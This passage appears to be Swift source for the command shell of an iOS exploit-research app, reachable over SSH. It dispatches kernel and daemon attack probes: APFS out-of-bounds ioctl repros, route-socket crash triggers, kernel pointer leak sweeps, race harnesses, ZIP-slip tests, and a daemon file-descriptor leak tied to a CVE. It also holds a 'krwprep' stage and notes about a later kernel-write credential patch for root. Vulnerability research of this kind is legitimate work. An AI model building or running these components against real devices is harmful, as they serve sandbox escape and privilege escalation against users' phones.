          peekmem HEX [NQ] read NQ 8-byte words at HEX (own address space,
                            vm_read_overwrite; unreadable -> kr=code). Sees
                            the shared cache: landed writes are visible
          fdleak [PATH] [PROBE...]
                            CVE-2026-112706 path: ask
                            com.apple.coremedia.mediaplaybackd.bytestream.xpc to
                            open an absolute path with the DAEMON's credentials
                            and vend back the descriptor. Runs the control (our
                            own open(), must be EPERM) first, then the handshake,
                            then boundary probes.
          xpcsend SVC [K=V...]
          sbxread TOKEN PATH  consume a sandbox extension, then read PATH
                            send one XPC dictionary to mach service SVC and
                            classify the reply (invalid/timeout/dictionary/error).
                            The delivery half of the root-surface audit: a
                            resolvable name is not the same as an accepted send.
          calzip [all|ctl|atk|abs [TARGET]|dotd|info]
                            CalendarFoundation attachment-unzip probe: builds
                            ZIP-slip archives in Documents, runs the live
                            `_UnzipArchive` (BOMCopier {extractPKZip}) on them,
                            and reports whether an entry landed outside the
                            requested destination.
          env | echo ...    environment / echo
          exit              close the channel
        Root (uid 0) requires stage C's kernel-write ucred patch.
        """

    /// exec request: run one command, then exit. shell request: announce,
    /// then read commands line-by-line from stdin until EOF or "exit".
    func run(command: String?) {
        work.async { [weak self] in
            guard let self = self else { return }
            if let cmd = command, !cmd.isEmpty {
                self.execute(cmd)
                if self.isAlive { self.finish() }
            } else {
                self.emit("SPBY built-in shell (no /bin/sh: sandbox EPERM; type 'help')\n")
            }
        }
    }

    func write(_ data: Data) {
        work.async { [weak self] in
            guard let self = self, self.isAlive else { return }
            self.stdinBuffer.append(data)
            self.drainLines()
        }
    }

    func shutdownStdin() {
        work.async { [weak self] in
            guard let self = self else { return }
            self.stdinClosed = true
            if self.stdinBuffer.isEmpty { self.finish() }
        }
    }

    func terminate() {
        work.async { [weak self] in self?.finish() }
    }

    // MARK: internals — all state confined to `work`

    private func drainLines() {
        while let nl = stdinBuffer.firstIndex(of: 0x0A) {
            let lineData = stdinBuffer.subdata(in: stdinBuffer.startIndex..<nl)
            stdinBuffer.removeSubrange(stdinBuffer.startIndex...nl)
            guard let line = String(data: lineData, encoding: .utf8) else { continue }
            if line.trimmingCharacters(in: .whitespaces) == "exit" {
                finish()
                return
            }
            execute(line)
            guard isAlive else { return }
            emit("spby(no-tty)> ")
        }
        if stdinClosed && stdinBuffer.isEmpty { finish() }
    }

    private func finish() {
        guard !exited else { return }
        exited = true
        isAlive = false
        onExit?(0)
    }

    // MARK: In-app console bridge

    /// When set, `emit` accumulates into `captureBuffer` instead of writing to
    /// the SSH channel. This is what lets the UI reuse the whole command
    /// surface without a socket: the interpreter is unchanged, only the sink
    /// moves.
    private var capturing = false
    private var captureBuffer = ""

    /// Run one built-in command line and return everything it wrote.
    /// Serialised by the caller (`ShellBridge` runs it on its own queue), and
    /// safe to call with no SSH session present.
    ///
    /// RE-ENTRANT: state is saved and restored around the call, so a command
    /// that itself invokes the bridge (the `selftest` command does, to exercise
    /// this exact path) does not clobber the outer capture.
    func consoleOutput(_ line: String) -> String {
        let savedFlag = capturing
        let savedBuf = captureBuffer
        capturing = true
        captureBuffer = ""
        for cmd in line.split(separator: "\n") {
            execute(String(cmd))
        }
        let out = captureBuffer
        capturing = savedFlag
        captureBuffer = savedBuf
        return out
    }

    private func emit(_ text: String) {
        if capturing {
            captureBuffer += text
            return
        }
        onData?(Data(text.utf8))
    }

    private func execute(_ line: String) {
        let parts = tokenize(line)
        guard !parts.isEmpty else { return }
        let out: String
        switch parts[0] {
        case "help": out = Self.helpText + "\n"
        case "helper": out = cmdHelper(args: Array(parts.dropFirst()))
        case "id": out = cmdID()
        case "apfsrep": out = cmdApfsRep(args: Array(parts.dropFirst()))
        case "apfsuc": out = cmdApfsUC(args: Array(parts.dropFirst()))
        case "rtgw": out = cmdRtGw(args: Array(parts.dropFirst()))
        case "krwprep": out = cmdKRWPrep(args: Array(parts.dropFirst()))
        case "whoami": out = pwName(getuid()) + "\n"
        case "jit": out = JitProbe.run(includeExecution: parts.dropFirst().contains("exec")) + "\n"
        case "xpcprobe": out = cmdXpcProbe(args: Array(parts.dropFirst()))
        case "lzleak": out = cmdLzLeak(args: Array(parts.dropFirst()))
        case "lzgroom": out = cmdLzGroom(args: Array(parts.dropFirst()))
        case "spawnprobe": out = cmdSpawnProbe(args: Array(parts.dropFirst()))
        case "taskinfoprobe": out = cmdTaskInfoProbe(args: Array(parts.dropFirst()))
        case "uid0": out = cmdUID0()
        case "tryroot": out = cmdTryRoot(args: Array(parts.dropFirst()))
        case "uname": out = cmdUname(args: Array(parts.dropFirst()))
        case "pwd": out = cwd + "\n"
        case "cd":
            let target = parts.count > 1 ? resolve(parts[1]) : pwDir()
            var isDir: ObjCBool = false
            if FileManager.default.fileExists(atPath: target, isDirectory: &isDir),
               isDir.boolValue {
                cwd = target
                out = ""
            } else {
                out = "cd: \(target): not a directory\n"
            }
        case "ls": out = cmdLS(args: Array(parts.dropFirst()))
        case "cat": cmdCat(args: Array(parts.dropFirst())); return
        case "ps": out = cmdPS()
        case "daemons": out = cmdDaemons(Array(parts.dropFirst()))
        case "ent": out = cmdEntitlements()
        case "reg": out = cmdRegistry(args: Array(parts.dropFirst()))
        case "probe": out = cmdProbe(args: Array(parts.dropFirst()))
        case "surfoext": out = cmdProbe(args: ["-surfoext"])
        case "dirace": out = cmdDIRace(args: Array(parts.dropFirst()))
        case "ipcrace": out = cmdIpcRace(args: Array(parts.dropFirst()))
        case "race": out = cmdRace(args: Array(parts.dropFirst()))
        case "ave": out = cmdAVE(args: Array(parts.dropFirst()))
        case "jpeg": out = cmdJPEG(args: Array(parts.dropFirst()))
        case "ioscall": out = cmdIOSCall(args: Array(parts.dropFirst()))
        case "iosscan": out = cmdIOSScan(args: Array(parts.dropFirst()))
        case "iosnotify": out = cmdIOSNotify(args: Array(parts.dropFirst()))
        case "iospin": out = cmdIOSPin(args: Array(parts.dropFirst()))
        case "ioscensus": out = cmdIOSCensus(args: Array(parts.dropFirst()))
        case "ios17observe": out = cmdIOS17Observe(args: Array(parts.dropFirst()))
        case "iosclirace": out = cmdIOSCliRace(args: Array(parts.dropFirst()))
        case "iosrace": out = cmdIOSRace(args: Array(parts.dropFirst()))
        case "metalfuzz": out = cmdMetalFuzz(args: Array(parts.dropFirst()))
        case "metalblit": out = cmdMetalBlit(args: Array(parts.dropFirst()))
        case "agxfuzz": out = cmdAGXFuzz(args: Array(parts.dropFirst()))
        case "svclookup": out = cmdSvcLookup(args: Array(parts.dropFirst()))
        case "tsync": out = cmdTimeSync(args: Array(parts.dropFirst()))
        case "amfid":
            let rest = Array(parts.dropFirst())
            if rest.first == "fuzz" {
                out = AmfidProbe.fuzz(count: rest.count > 1 ? (Int(rest[1]) ?? 64) : 64,
                                      seed: rest.count > 2 ? (UInt64(rest[2], radix: 16) ?? 0) : 0)
                    .joined(separator: "\n") + "\n"
            } else {
                out = AmfidProbe.run(mode: rest.first ?? "control",
                                     arg: rest.count > 1 ? rest[1] : nil)
            }
        case "fontprobe": out = cmdFontProbe(args: Array(parts.dropFirst()))
        case "mtshader": out = cmdMTShader(args: Array(parts.dropFirst()))
        case "mtfuzz": out = cmdMTFuzz(args: Array(parts.dropFirst()))
        case "dyld": out = cmdDyld(args: Array(parts.dropFirst()))
        case "fdleak": out = cmdFdLeak(args: Array(parts.dropFirst()))
        case "xpcsend": out = cmdXPCSend(args: Array(parts.dropFirst()))
        case "sbxread": out = cmdSandboxRead(args: Array(parts.dropFirst()))
        case "sbmcm": out = SandboxMCM.run(args: Array(parts.dropFirst()))
        case "sbmlist": out = SandboxPaths.run(args: Array(parts.dropFirst()))
        case "calzip": out = CalendarZip.run(args: Array(parts.dropFirst()))
        case "apps": out = SandboxMCM.run(args: ["apps"] + Array(parts.dropFirst()))
        case "appipa": out = SandboxMCM.run(args: ["appipa"] + Array(parts.dropFirst()))
        case "unseal": out = IPAUnseal.run(args: Array(parts.dropFirst()))
        case "decmpfs": out = cmdDecmpfs(args: Array(parts.dropFirst()))
        case "missed": out = MissedSpot.run(args: Array(parts.dropFirst()))
        case "appendfile": out = cmdAppendFile(args: Array(parts.dropFirst()))
        case "cmop": out = cmdCMOp(args: Array(parts.dropFirst()))
        case "cmsweep": out = cmdCMSweep(args: Array(parts.dropFirst()))
        case "cmraw": out = cmdCMRaw(args: Array(parts.dropFirst()))
        case "cmkey": out = cmdCMKey(args: Array(parts.dropFirst()))
        case "writefile": out = cmdWriteFile(args: Array(parts.dropFirst()))
        case "readfile": out = cmdReadFile(args: Array(parts.dropFirst()))
        case "statfile": out = cmdStatFile(args: Array(parts.dropFirst()))
        case "peekmem": out = cmdPeekMem(args: Array(parts.dropFirst()))
        case "cgbias": out = cmdCGBias(args: Array(parts.dropFirst()))
        case "shading": out = cmdShading(args: Array(parts.dropFirst()))
        case "112611": out = cmdShading112611()
        case "docdir": out = cmdDocDir(Array(parts.dropFirst()))
        case "selfpath": out = cmdSelfPath(Array(parts.dropFirst()))
        case "pdfdraw": out = cmdPDFDraw(args: Array(parts.dropFirst()))
        case "pdfpreview": out = cmdPDFPreview(args: Array(parts.dropFirst()))
        case "chain":
            cmdChain(args: Array(parts.dropFirst()))
            return
        case "lpheic": out = cmdLPHeic(args: Array(parts.dropFirst()))
        case "qltest": out = cmdQLTest(args: Array(parts.dropFirst()))
        case "vtprobe":
            out = VTProbe.run(slices: parts.count > 1 ? (Int(parts[1]) ?? 1) : 1)
                .joined(separator: "\n") + "\n"
        case "vtprobe-ext":
            out = VTProbe.runAnnexB(relPath: parts.count > 1 ? parts[1] : "")
                .joined(separator: "\n") + "\n"
        case "vtjpeg":
            out = VTProbe.runJPEG().joined(separator: "\n") + "\n"
        case "avread":
            out = VTProbe.runAVRead(relPath: parts.count > 1 ? parts[1] : "",
                                    native: parts.count > 2 && parts[2] == "native")
                .joined(separator: "\n") + "\n"
        case "avplay":
            out = VTProbe.runAVPlay(relPath: parts.count > 1 ? parts[1] : "")
                .joined(separator: "\n") + "\n"
        case "avthumb":
            out = VTProbe.runAVThumb(relPath: parts.count > 1 ? parts[1] : "")
                .joined(separator: "\n") + "\n"
        case "anefuzz": out = cmdANEFuzz(args: Array(parts.dropFirst()))
        case "anemap": out = cmdANEMap(args: Array(parts.dropFirst()))
        case "anemapio": out = cmdANEMapIO(args: Array(parts.dropFirst()))
        case "iomap": out = cmdIOMap(args: Array(parts.dropFirst()))
        case "anetype": out = cmdANEType(args: Array(parts.dropFirst()))
        case "aneasync": out = cmdANEAync(args: Array(parts.dropFirst()))
        case "anecall": out = cmdANECall(args: Array(parts.dropFirst()))
        case "anecseq": out = cmdANECSeq(args: Array(parts.dropFirst()))
        case "aneprobe": out = cmdANEProbe(args: Array(parts.dropFirst()))
        case "aneprog": out = cmdANEProg(args: Array(parts.dropFirst()))
        case "anepdesc": out = cmdANEPDesc(args: Array(parts.dropFirst()))
        case "aneoob": out = cmdANEOOB(args: Array(parts.dropFirst()))
        case "surfhunt": out = cmdSurfHunt(args: Array(parts.dropFirst()))
        case "clcdfuzz": out = cmdCLCDFuzz(args: Array(parts.dropFirst()))
        case "scalerfuzz": out = cmdScalerFuzz(args: Array(parts.dropFirst()))
        case "scalerprops": out = cmdScalerProps(args: Array(parts.dropFirst()))
        case "scalertear": out = cmdScalerTear(args: Array(parts.dropFirst()))
        case "scalerleak": out = cmdScalerLeak(args: Array(parts.dropFirst()))
        case "scalermode": out = cmdScalerMode(args: Array(parts.dropFirst()))
        case "imffuzz": out = cmdIMFFuzz(args: Array(parts.dropFirst()))
        case "imfbringup": out = cmdIMFBringup(args: Array(parts.dropFirst()))
        case "imfrace": out = cmdIMFRace(args: Array(parts.dropFirst()))
        case "imfrace5": out = cmdIMFRace5(args: Array(parts.dropFirst()))
        case "imfrace5b": out = cmdIMFRace5b(args: Array(parts.dropFirst()))
        case "fuzzsvc": out = cmdFuzzSvc(args: Array(parts.dropFirst()))
        case "fuzzscan": out = cmdFuzzScan(args: Array(parts.dropFirst()))
        case "fuzzcoverage": out = cmdFuzzCoverage(args: Array(parts.dropFirst()))
        case "cfuzz": out = cmdContentFuzz(args: Array(parts.dropFirst()))
        case "svcscan": out = cmdSvcScan(args: Array(parts.dropFirst()))
        case "aveuc": out = cmdAVEUserClientProbe()
        case "selsweep": out = cmdSelSweep(args: Array(parts.dropFirst()))
        case "jrace": out = cmdJRace(args: Array(parts.dropFirst()))
        case "bgrace": out = cmdBGRace(args: Array(parts.dropFirst()))
        case "madvprobe": out = cmdMadvProbe(args: Array(parts.dropFirst()))
        case "clcd2": out = cmdCLCD2(args: Array(parts.dropFirst()))
        case "anelb": out = cmdANELB(args: Array(parts.dropFirst()))
        case "gcprobe": out = cmdGCProbe(args: Array(parts.dropFirst()))
        case "avcfuzz": out = cmdAVCFuzz(args: Array(parts.dropFirst()))
        case "necpfuzz":
            out = NECPProbe.run().joined(separator: "\n") + "\n"
        case "ipcfuzz":
            let ia = Array(parts.dropFirst())
            let ops = ia.count > 0 ? (Int(ia[0]) ?? 2500) : 2500
            let th = ia.count > 1 ? (Int(ia[1]) ?? 2) : 2
            let clampedTh = max(1, min(th, 6))
            out = IpcPortProbe.run(ops: ops, threads: clampedTh).joined(separator: "\n") + "\n"
        case "ipclong":
            let ia = Array(parts.dropFirst())
            if ia.first == "stop" {
                out = IpcLongRun.stop().joined(separator: "\n") + "\n"
            } else if ia.first == "status" {
                out = IpcLongRun.statusLines().joined(separator: "\n") + "\n"
            } else if ia.first == "tail" {
                let n = ia.count > 1 ? (Int(ia[1]) ?? 30) : 30
                out = IpcLongRun.tail(lines: n).joined(separator: "\n") + "\n"
            } else {
                let mins = ia.count > 0 ? (Int(ia[0]) ?? 480) : 480
                let ops = ia.count > 1 ? (Int(ia[1]) ?? 40_000) : 40_000
                let th = ia.count > 2 ? (Int(ia[2]) ?? 6) : 6
                out = IpcLongRun.start(minutes: mins, ops: ops, threads: th).joined(separator: "\n") + "\n"
            }
        case "ipc1race":
            let ia = Array(parts.dropFirst())
            let secs = ia.count > 0 ? (Int(ia[0]) ?? 30) : 30
            let th = ia.count > 1 ? (Int(ia[1]) ?? 4) : 4
            let mode = ia.count > 2 ? ia[2] : "grow"
            out = IpcRace1.run(seconds: secs, threads: th)
                .joined(separator: "\n") + "\n"
            _ = mode
        case "dnnotify":
            let ia = Array(parts.dropFirst())
            let secs = ia.count > 0 ? (Int(ia[0]) ?? 30) : 30
            let th = ia.count > 1 ? (Int(ia[1]) ?? 4) : 4
            let mode = ia.count > 2 ? ia[2] : "ring"
            out = DnnotifyRace.run(seconds: secs, threads: th, mode: mode)
                .joined(separator: "\n") + "\n"
        case "ptmxrace":
            let ia = Array(parts.dropFirst())
            let secs = ia.count > 0 ? (Int(ia[0]) ?? 30) : 30
            let th = ia.count > 1 ? (Int(ia[1]) ?? 4) : 4
            let mode = ia.count > 2 ? ia[2] : "close"
            out = PtmxKqueueRace.run(seconds: secs, threads: th, mode: mode)
                .joined(separator: "\n") + "\n"
        case "wdqrace":
            let ia = Array(parts.dropFirst())
            let secs = ia.count > 0 ? (Int(ia[0]) ?? 30) : 30
            let th = ia.count > 1 ? (Int(ia[1]) ?? 6) : 6
            let sp = ia.count > 2 ? (Int(ia[2]) ?? 2) : 2
            out = WqPtrRace.run(seconds: secs, threads: th, spawners: sp)
                .joined(separator: "\n") + "\n"
        case "wdqscan":
            let ia = Array(parts.dropFirst())
            let n = ia.count > 0 ? (Int(ia[0]) ?? 512) : 512
            out = WqPtrRace.scan(count: n).joined(separator: "\n") + "\n"
        case "mcjoin":
            out = McastRace.reach().joined(separator: "\n") + "\n"
        case "mcrace":
            let ia = Array(parts.dropFirst())
            let secs = ia.count > 0 ? (Int(ia[0]) ?? 30) : 30
            let th = ia.count > 1 ? (Int(ia[1]) ?? 4) : 4
            let mode = ia.count > 2 ? ia[2] : "mix"
            out = McastRace.run(seconds: secs, threads: th, mode: mode)
                .joined(separator: "\n") + "\n"
        case "iokmap":
            let ia = Array(parts.dropFirst())
            let secs = ia.count > 0 ? (Int(ia[0]) ?? 30) : 30
            let th = ia.count > 1 ? (Int(ia[1]) ?? 4) : 4
            out = IokMapperProbe.run(seconds: secs, threads: th).joined(separator: "\n") + "\n"
        case "portcount":
            // Report actual IPC entry table size via mach_port_space_basic_info
            // so ipc1race's burst can be sized to exceed the table capacity.
            // iisb_table_size = allocated slots; iisb_table_inuse = used slots.
            var binfo = ipc_info_space_basic_t()
            let pckr = mach_port_space_basic_info(mach_task_self_, &binfo)
            if pckr == KERN_SUCCESS {
                let tableSize = binfo.iisb_table_size
                let inUse = binfo.iisb_table_inuse
                let headroom = tableSize > inUse ? tableSize - inUse : 0
                out = "portcount: table_size=\(tableSize) in_use=\(inUse) headroom=\(headroom)\n"
                    + "burst_needed: \(headroom + 128) ports to reliably trigger grow\n"
            } else {
                out = "portcount: mach_port_space_basic_info kr=\(pckr)\n"
            }
        case "dupertest":
            out = DuperLeadsProbe.run().joined(separator: "\n") + "\n"
        case "astcfuzz":
            let a = Array(parts.dropFirst())
            let sub = a.first ?? "astc_vectors"
            let lim = a.count > 1 ? (Int(a[1]) ?? 40) : 40
            out = AstcProbe.run(subdir: sub, limit: lim).joined(separator: "\n") + "\n"
        case "fivetrack": out = cmdFiveTrack(args: Array(parts.dropFirst()))
        case "tracetail": out = cmdTraceTail(args: Array(parts.dropFirst()))
        case "reuseprobe": out = cmdReuseProbe(args: Array(parts.dropFirst()))
        case "iosleak6": out = cmdIOSLeak6(args: Array(parts.dropFirst()))
        case "ios34": out = cmdIOS34(args: Array(parts.dropFirst()))
        case "f1test": out = cmdF1Test(args: Array(parts.dropFirst()))
        case "selftest": out = cmdSelfTest()
        case "sysctl": out = cmdSysctl(args: Array(parts.dropFirst()))
        case "ksysfuzz": out = cmdKSysFuzz(args: Array(parts.dropFirst()))
        case "kernleak": out = cmdKernLeak(args: Array(parts.dropFirst()))
        case "csymfuzz": out = cmdCSymFuzz(args: Array(parts.dropFirst()))
        case "env":
            out = ProcessInfo.processInfo.environment
                .map { "\($0.key)=\($0.value)" }.sorted().joined(separator: "\n") + "\n"
        case "echo": out = parts.dropFirst().joined(separator: " ") + "\n"
        case "quit": finish(); return
        default:
            out = "builtin: unknown command '\(parts[0])' (try 'help')\n"
        }
        if !out.isEmpty { emit(out) }
    }

    private func cmdHelper(args: [String]) -> String {
        let sub = args.first ?? "status"
        switch sub {
        case "start":
            NotificationCenter.default.post(name: .spbyStartHelper, object: nil)
            if SPBYHelperControl.isServing?() == true {
                return "helper: already serving SPTM on :5350\n"
            }
            return "helper: start posted — SPTM listener should bind :5350\n"
        case "status":
            if SPBYHelperControl.isServing?() == true {
                return "helper: serving SPTM on :5350\n"
            }
            return "helper: not serving (run 'helper start' or tap Start helper in app)\n"
        default:
            return "helper: start|status\n"
        }
    }

    /// apfsrep [reason] [subcmd] — drive the APFS `spec_telemetry` ioctl
    /// (0xc0f84a7e) against a file in our own container after forging the
    /// residency reason in the `com.apple.apfs.spec_telemetry` xattr.
    ///
    /// reason >= 7 lands outside the 7-slot per-reason arrays on 27.0.1 (OOB
    /// read+write into the neighbouring record); 27.2.1 rejects it with EINVAL.
    private func cmdApfsRep(args: [String]) -> String {
        let reason = args.count > 0 ? (UInt16(args[0]) ?? 15) : 15
        let sub = Int32(args.count > 1 ? (Int32(args[1]) ?? 2) : 2)
        let path = NSHomeDirectory() + "/Documents/apfsrep.bin"

        FileManager.default.createFile(atPath: path, contents: Data(repeating: 0, count: 4096))

        var out = [CChar](repeating: 0, count: 512)
        let rc = path.withCString { p in
            apfsrep_run(p, reason, sub, &out, out.count)
        }
        let body = String(cString: out)
        return "file=\(path) result=\(rc)\n" + body
    }

    /// apfsuc [reason] — same repro through AppleAPFSVolumeBSDClient's
    /// externalMethod (the vnop does not handle 0xc0f84a7e).
    private func cmdApfsUC(args: [String]) -> String {
        let reason = args.count > 0 ? (UInt16(args[0]) ?? 15) : 15
        var out = [CChar](repeating: 0, count: 768)
        _ = apfsuc_run(reason, &out, out.count)
        return String(cString: out)
    }

    /// rtgw [alen] [nlen] — write an AF_ROUTE RTM_GET carrying a sockaddr_dl
    /// whose lengths disagree; traps a vulnerable rt_setgate (brk #0x5519).
    private func cmdRtGw(args: [String]) -> String {
        let alen = args.count > 0 ? (Int32(args[0]) ?? 6) : 6
        let nlen = args.count > 1 ? (Int32(args[1]) ?? 0) : 0
        let mtype = args.count > 2 ? (Int32(args[2]) ?? 4) : 4
        let addrs = args.count > 3 ? (Int32(args[3]) ?? 3) : 3
        var out = [CChar](repeating: 0, count: 256)
        let st = args.count > 4 ? (Int32(args[4]) ?? 3) : 3
        _ = rtgw_run(alen, nlen, mtype, addrs, st, &out, out.count)
        return String(cString: out)
    }

    private func cmdID() -> String {
        let uid = getuid(), euid = geteuid(), gid = getgid()
        var s = "uid=\(uid)(\(pwName(uid))) euid=\(euid)(\(pwName(euid))) " +
                "gid=\(gid)(\(grName(gid)))\n"
        if uid != 0 {
            s += "(not root — stage C's kernel-write ucred patch has not landed)\n"
        }
        return s
    }

    /// krwprep — assemble the three prerequisites for a future, independently
    /// verified kernel-memory backend. This command is intentionally a
    /// readiness harness, not a privilege-escalation primitive:
    ///
    ///   sandbox  records the actual app identity and denied/allowed paths;
    ///   leak     replays the existing decmpfs readback and requires a stable
    ///            kernel-shaped qword at one offset across every sample;
    ///   race     runs an existing bounded race with an explicit crash oracle.
    ///
    /// No address supplied by a caller is dereferenced, and no credential or
    /// kernel pointer is modified. A later kread/kwrite implementation must
    /// provide its own target proof and pass the gates below before it can be
    /// wired into stage C.
    private func cmdKRWPrep(args: [String]) -> String {
        let stage = (args.first ?? "status").lowercased()
        var lines: [String] = [
            "krwprep — kernel-memory readiness (diagnostic only)",
            "  target proof: CLOSED until a controlled address change is observed",
            "  kread backend: NONE",
            "  kwrite backend: NONE"
        ]

        func sandboxStage() {
            let uid = getuid()
            let euid = geteuid()
            let gid = getgid()
            lines.append("sandbox: uid=\(uid) euid=\(euid) gid=\(gid)")
            lines.append("sandbox: app container=\(NSHomeDirectory())")
            lines.append("sandbox: entitlements:")
            lines.append(contentsOf: cmdEntitlements().split(separator: "\n").map(String.init)
                .map { "  \($0)" })

            let own = FileManager.default.urls(for: .documentDirectory,
                                               in: .userDomainMask)[0]
            let probe = own.appendingPathComponent("krwprep_sandbox_probe")
            do {
                try Data([0x53, 0x50, 0x42, 0x59]).write(to: probe,
                                                         options: .atomic)
                let ok = (try? Data(contentsOf: probe))?.count == 4
                try? FileManager.default.removeItem(at: probe)
                lines.append("sandbox: own Documents read/write=\(ok ? "ok" : "failed")")
            } catch {
                lines.append("sandbox: own Documents read/write=failed (\(error))")
            }

            for path in ["/var/root", "/private/var/root", "/System/Library"] {
                let fd = open(path, O_RDONLY)
                if fd >= 0 {
                    close(fd)
                    let label = path == "/System/Library" ? "public-read" : "opened (unexpected)"
                    lines.append("sandbox: \(path)=\(label)")
                } else {
                    lines.append("sandbox: \(path)=denied errno=\(errno)")
                }
            }

            let pageSize = 0x4000
            let p = mmap(nil, pageSize, PROT_READ | PROT_WRITE,
                         MAP_ANON | MAP_PRIVATE, -1, 0)
            if let p, p != MAP_FAILED {
                p.assumingMemoryBound(to: UInt8.self).initialize(repeating: 0x5a,
                                                                  count: pageSize)
                var outSize: vm_size_t = 0
                let kr = vm_read_overwrite(mach_task_self_,
                                           vm_address_t(UInt(bitPattern: p)),
                                           vm_size_t(16),
                                           vm_address_t(UInt(bitPattern: p)),
                                           &outSize)
                lines.append(String(format: "sandbox: self vm_read_overwrite kr=0x%x bytes=%u",
                                    kr, outSize))
                _ = munmap(p, pageSize)
            } else {
                lines.append("sandbox: anonymous mmap=failed errno=\(errno)")
            }
            lines.append("sandbox verdict: measurement only; no sandbox bypass")
        }

        func leakStage() {
            let requested = args.dropFirst().first.flatMap { Int($0) } ?? 3
            let runs = min(max(requested, 1), 8)
            let log = DecmpfsSweep.Log()
            let gate = DecmpfsSweep.stepZeroGate(log)
            lines.append("leak: decmpfs xattr gate=\(gate ? "passed" : "failed")")
            guard gate else {
                lines.append("leak verdict: not attempted because the sandbox gate failed")
                return
            }
            let docs = FileManager.default.urls(for: .documentDirectory,
                                                in: .userDomainMask)[0]
            let readDir = docs.appendingPathComponent("decmpfs_reads")
            let prefix = "chunked-produce0-one_r"
            // repeatSweep uses deterministic r1..rN names. Remove only this
            // vector's old captures first so the gate is based exclusively on
            // the samples produced by this invocation; otherwise a positive
            // result could be inherited from a previous campaign.
            let oldNames = (try? FileManager.default.contentsOfDirectory(atPath: readDir.path))?
                .filter { $0.hasPrefix(prefix) && $0.hasSuffix(".bin") } ?? []
            for name in oldNames {
                try? FileManager.default.removeItem(at: readDir.appendingPathComponent(name))
            }

            lines.append(contentsOf: DecmpfsSweep.repeatSweep(
                times: runs, only: ["chunked-produce0-one"]))

            let names = (try? FileManager.default.contentsOfDirectory(atPath: readDir.path))?
                .filter { $0.hasPrefix(prefix) && $0.hasSuffix(".bin") }
                .sorted() ?? []
            var byOffset: [Int: [UInt64]] = [:]
            var kernelQwords = 0
            func isKernelShaped(_ v: UInt64) -> Bool {
                v >= 0xffff_0000_0000_0000
            }
            for name in names {
                guard let data = try? Data(contentsOf: readDir.appendingPathComponent(name)) else {
                    continue
                }
                if data.count < 8 { continue }
                for off in stride(from: 0, through: data.count - 8, by: 8) {
                    let value = data.withUnsafeBytes {
                        $0.loadUnaligned(fromByteOffset: off, as: UInt64.self)
                    }
                    if isKernelShaped(value) { kernelQwords += 1 }
                    byOffset[off, default: []].append(value)
                }
            }
            var stable = 0
            if names.count > 0 {
                for values in byOffset.values where values.count == names.count {
                    guard let first = values.first, first != 0,
                          isKernelShaped(first), values.allSatisfy({ $0 == first }) else {
                        continue
                    }
                    stable += 1
                }
            }
            lines.append("leak samples=\(names.count) kernel-shaped-qwords=\(kernelQwords) " +
                         "stable-same-offset=\(stable)")
            if stable > 0 {
                lines.append("leak verdict: candidate only; still no arbitrary kernel read")
            } else {
                lines.append("leak verdict: unstable/absent; kread gate remains CLOSED")
            }
        }

        func raceStage() {
            let mode = args.dropFirst().first?.lowercased() ?? "ipc"
            if mode == "sptm" {
                let iters = min(max(args.dropFirst(2).first.flatMap { Int($0) } ?? 2, 1), 8)
                let rounds = min(max(args.dropFirst(3).first.flatMap { Int($0) } ?? 1, 1), 4)
                let fireMode = args.dropFirst(4).first ?? "maphold"
                lines.append(contentsOf: cmdRace(args: [String(iters), String(rounds), fireMode]
                    + Array(args.dropFirst(5)))
                    .split(separator: "\n").map(String.init))
            } else if mode == "ipc1" || mode == "targeted" {
                let seconds = min(max(args.dropFirst(2).first.flatMap { Int($0) } ?? 10, 2), 60)
                let threads = min(max(args.dropFirst(3).first.flatMap { Int($0) } ?? 2, 2), 4)
                lines.append("race mode: targeted ipc1 producer race (resource-heavy)")
                lines.append(contentsOf: IpcRace1.run(seconds: seconds, threads: threads))
            } else {
                let seconds = min(max(args.dropFirst(2).first.flatMap { Int($0) } ?? 30, 2), 300)
                let threads = min(max(args.dropFirst(3).first.flatMap { Int($0) } ?? 4, 2), 8)
                let ops = min(max(seconds * 2000, 1000), 20000)
                lines.append("race mode: bounded notification stress (use 'ipc1' for targeted producer race)")
                lines.append(contentsOf: IpcPortProbe.run(ops: ops, threads: threads))
            }
            lines.append("race verdict: survival or KERN_SUCCESS is not kread/kwrite")
        }

        switch stage {
        case "sandbox": sandboxStage()
        case "leak": leakStage()
        case "race": raceStage()
        case "status":
            sandboxStage()
            lines.append("status: run 'krwprep leak 3' and 'krwprep race ipc 30 4' for bounded checks")
        case "all":
            sandboxStage()
            leakStage()
            raceStage()
        default:
            return "usage: krwprep [status|sandbox|leak [1..8]|race ipc [sec] [threads]|race ipc1 [sec] [threads]|race sptm [iters] [rounds] [mode]|all]\n"
        }
        return lines.joined(separator: "\n") + "\n"
    }

    /// Mach-lookup probe. `aned` is the only process holding the ANE IOKit
    /// entitlement, so before building anything else it matters whether the
    /// sandbox lets this app look its service up at all. A successful connect
    /// returns the peer pid; a refusal surfaces as CONNECTION_INVALID.
    ///
    /// Swift marks the XPC C API unavailable on iOS, so the four calls are
    /// bound out of libxpc by name. A peer pid above zero means launchd
    /// accepted the lookup and a daemon answered.
    private func cmdLzLeak(args: [String]) -> String {
        let loops = min(max(Int(args.first ?? "4") ?? 4, 1), 64)
        var buf = [CChar](repeating: 0, count: 4096)
        let nz = lzleak_run(Int32(loops), &buf, buf.count)
        return String(cString: buf) + "lzleak: total nonzero \(nz)\n"
    }

    /// lzgroom [arm|probe] [churn] [loops] — leak-quality measurement.
    /// Every arm churns one page source, then decodes and scores the pages.
    private func cmdLzGroom(args: [String]) -> String {
        var buf = [CChar](repeating: 0, count: 65536)
        if args.first == "probe" {
            _ = lzgroom_probe(&buf, buf.count)
            return String(cString: buf)
        }
        let mode = args.first ?? "none"
        let churn = max(Int(args.count > 1 ? args[1] : "0") ?? 0, 0)
        let loops = min(max(Int(args.count > 2 ? args[2] : "8") ?? 8, 1), 32)
        let score = lzgroom_run(mode, Int32(churn), Int32(loops), &buf, buf.count)
        return String(cString: buf) + "lzgroom: score \(score)\n"
    }

    private func cmdXpcProbe(args: [String]) -> String {
        var names = [
            "com.apple.appleneuralengine.private",
            "com.apple.appleneuralengine",
            "com.apple.aned",
        ]
        if !args.isEmpty { names = args }

        typealias CreateFn = @convention(c) (UnsafePointer<CChar>, DispatchQueue?, UInt64) -> UnsafeMutableRawPointer?
        typealias ResumeFn = @convention(c) (UnsafeMutableRawPointer?) -> Void
        typealias CancelFn = @convention(c) (UnsafeMutableRawPointer?) -> Void
        typealias GetPidFn = @convention(c) (UnsafeMutableRawPointer?) -> Int32
